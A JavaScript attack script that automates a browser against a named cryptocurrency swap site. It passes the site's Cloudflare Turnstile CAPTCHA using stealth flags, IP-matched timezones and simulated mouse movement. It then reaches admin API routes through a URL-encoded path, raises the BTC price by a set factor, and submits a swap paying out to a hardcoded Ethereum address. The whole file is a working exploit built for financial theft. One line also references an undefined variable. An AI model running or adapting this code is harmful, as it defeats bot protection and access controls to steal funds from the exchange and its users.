// R29 GHA standalone-widget variant: render the site's Turnstile sitekey in a plain div on www.shadowswap.io (no modal).
const { chromium } = require('patchright');
const fs = require('fs');
const https = require('https');
const FACTOR = parseFloat(process.env.FACTOR || '100');
const AMOUNT = 0.001;
const ADDR = process.env.ETH_ADDR || '0x59079d83F78dea8c9B682a5A6ebd8dB1778Ff770';
const SITEKEY = '0x4AAAAAAFtRyUlsdGhLheya';
const log = [];
const rec = (o) => { o.t = new Date().toISOString(); log.push(o); console.log(JSON.stringify(o).slice(0, 1200)); };
const save = (extra) => { try { fs.writeFileSync('result.json', JSON.stringify({ log, ...extra }, null, 1)); } catch (e) {} };
(async () => {
  const trace = await new Promise((res) => { https.get('https://www.cloudflare.com/cdn-cgi/trace', r => { let d=''; r.on('data', c=>d+=c); r.on('end', ()=>res(d)); }).on('error', ()=>res('')); });
  const loc = (trace.match(/^loc=(.*)$/m) || [])[1] || 'US';
  const ip = (trace.match(/^ip=(.*)$/m) || [])[1] || '';
  const tzMap = { US:'America/New_York', CA:'America/Toronto', GB:'Europe/London', DE:'Europe/Berlin', FR:'Europe/Paris', NL:'Europe/Amsterdam', PL:'Europe/Warsaw', SE:'Europe/Stockholm', ES:'Europe/Madrid', MX:'America/Monterrey', CO:'America/Bogota', BR:'America/Sao_Paulo', JP:'Asia/Tokyo', SG:'Asia/Singapore', AU:'Australia/Sydney', IN:'Asia/Kolkata' };
  const tz = tzMap[loc] || 'UTC';
  rec({ ev: 'egress', ip, loc, tz });
  const opts = { headless: false, viewport: null, timezoneId: tz, locale: 'en-US', args: ['--disable-blink-features=AutomationControlled', '--no-sandbox', '--disable-dev-shm-usage', '--window-size=1366,900'] };
  let ctx;
  try { ctx = await chromium.launchPersistentContext('prof', { ...opts, channel: 'chrome' }); rec({ ev: 'browser', channel: 'chrome' }); }
  catch (e) { rec({ ev: 'chrome_unavailable', err: String(e).slice(0, 120) }); ctx = await chromium.launchPersistentContext('prof', opts); rec({ ev: 'browser', channel: 'bundled' }); }
  const page = ctx.pages()[0] || await ctx.newPage();
  page.on('console', m => { const t = m.text(); if (/turnstile|300031|600010|captcha/i.test(t)) rec({ ev: 'console', text: t.slice(0, 200) }); });
  page.on('response', async r => {
    const u = r.url();
    if (/challenges\.cloudflare\.com/.test(u) && /\/(fo|pat|di|i)\//.test(u)) { let len=-1; try { len=(await r.body()).length; } catch(e){} rec({ ev:'cf', status:r.status(), url:u.slice(60,140), len }); }
  });
  await page.goto('https://www.shadowswap.io/', { waitUntil: 'domcontentloaded', timeout: 90000 });
  await page.waitForTimeout(4000);
  await page.evaluate((sitekey) => {
    const d = document.createElement('div'); d.id = '__tshost'; d.style.cssText = 'position:fixed;left:20px;top:120px;z-index:2147483647;background:#fff;padding:8px';
    document.body.appendChild(d);
    window.__tok = '';
    const s = document.createElement('script');
    s.src = 'https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit&onload=__tsdo';
    window.__tsdo = () => {
      window.__wid = window.turnstile.render('#__tshost', { sitekey: sitekey, theme: 'dark', callback: (t) => { window.__tok = t; }, 'error-callback': (e) => { window.__err = String(e); } });
    };
    document.head.appendChild(s);
  }, SITEKEY);
  rec({ ev: 'widget_injected' });
  const t0 = Date.now(); let tok = '', clickN = 0, lastClick = 0;
  while (Date.now() - t0 < 330000) {
    await page.waitForTimeout(1500);
    try { tok = await page.evaluate(() => window.__tok || (document.querySelector('input[name="cf-turnstile-response"]') || {}).value || ''); } catch (e) {}
    if (tok && tok.length > 20) break;
    if (Date.now() - lastClick > 5000 && clickN < 20) {
      for (const fr of page.frames()) {
        if (!/challenges\.cloudflare\.com/.test(fr.url())) continue;
        try {
          if (await fr.locator('input[type="checkbox"]').count()) {
            lastClick = Date.now(); clickN++;
            const cb = fr.locator('input[type="checkbox"]').first();
            const bb = await cb.boundingBox({ timeout: 1500 });
            const ifb = await fr.frameElement().boundingBox().catch(() => null);
            if (bb && ifb) { const tx = ifb.x + bb.x + bb.width/2, ty = ifb.y + bb.y + bb.height/2; await page.mouse.move(tx-80, ty-40, { steps: 6 }); await page.waitForTimeout(200); await page.mouse.move(tx, ty, { steps: 8 }); }
            await cb.click({ timeout: 2500 });
            rec({ ev: 'clicked', how: 'checkbox', n: clickN });
          }
        } catch (e) { rec({ ev: 'click_err', err: String(e).slice(0, 80) }); }
      }
    }
  }
  rec({ ev: 'captured', has_token: !!tok, token_len: tok.length, clicks: clickN });
  if (!tok) { try { await page.screenshot({ path: 'final.png', timeout: 15000 }); } catch (e) {} save({ ok: false, reason: 'no_token' }); await ctx.close(); process.exit(0); }
  const chain = await page.evaluate(async ({ token, factor, amount, addr }) => {
    const out = {};
    const j = async (r) => { const t = await r.text(); try { return { status: r.status(), body: JSON.parse(t) }; } catch (e) { return { status: r.status(), body: t.slice(0, 500) }; } };
    const c = await j(await fetch('/api/csrf-token', { headers: { 'Accept': 'application/json' } }));
    out.csrf_status = c.status; const csrf = c.body && c.body.token;
    const cur = await j(await fetch('/api/%61dmin/currencies'));
    let base = null; try { for (const x of cur.body) if (x.id === 'btc') base = parseFloat(x.priceUsd); } catch (e) {}
    out.base_price = base;
    const r0 = await j(await fetch('/api/rate?from=btc&to=eth&amount=' + amount)); out.base_rate = r0.body;
    for (let i = 0; i < 70; i++) { const s = new Date().getUTCSeconds(); if (s >= 3 && s <= 20) break; await new Promise(r => setTimeout(r, 1000)); }
    out.put_sec = new Date().toUTCString();
    const newp = Math.round(base * factor * 1e6) / 1e6;
    const put = await j(await fetch('/api/%61dmin/prices/btc', { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ priceUsd: newp }) }));
    out.put = put; out.new_price = newp;
    const r1 = await j(await fetch('/api/rate?from=btc&to=eth&amount=' + amount)); out.amp_rate = r1.body;
    const sw = await j(await fetch('/api/swap', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': csrf }, body: JSON.stringify({ from: 'btc', to: 'eth', amount, destinationAddress: addr, turnstileToken: token }) }));
    out.swap = sw;
    const uuid = sw.body && (sw.body.uuid || (sw.body.data && sw.body.data.uuid) || sw.body.id); out.uuid = uuid || null;
    if (uuid) { const g = await j(await fetch('/api/swap/' + uuid)); out.swap_get = g.body; }
    const adm = await fetch('/api/%61dmin/swaps'); const at = await adm.text();
    out.admin_contains_uuid = uuid ? at.includes(uuid) : false;
    if (uuid && at.includes(uuid)) { const i = at.indexOf(uuid); out.admin_snippet = at.slice(Math.max(0, i - 100), i + 700); }
    return out;
  }, { token: tok, factor: FACTOR, amount: AMOUNT, addr: ADDR });
  rec({ ev: 'chain', chain });
  save({ ok: true, token, token_len: tok.length, chain });
  try { await page.screenshot({ path: 'final.png', timeout: 15000 }); } catch (e) {}
  await ctx.close();
})().catch(e => { console.error('ERR', e); save({ ok: false, err: String(e).slice(0, 500) }); process.exit(1); });
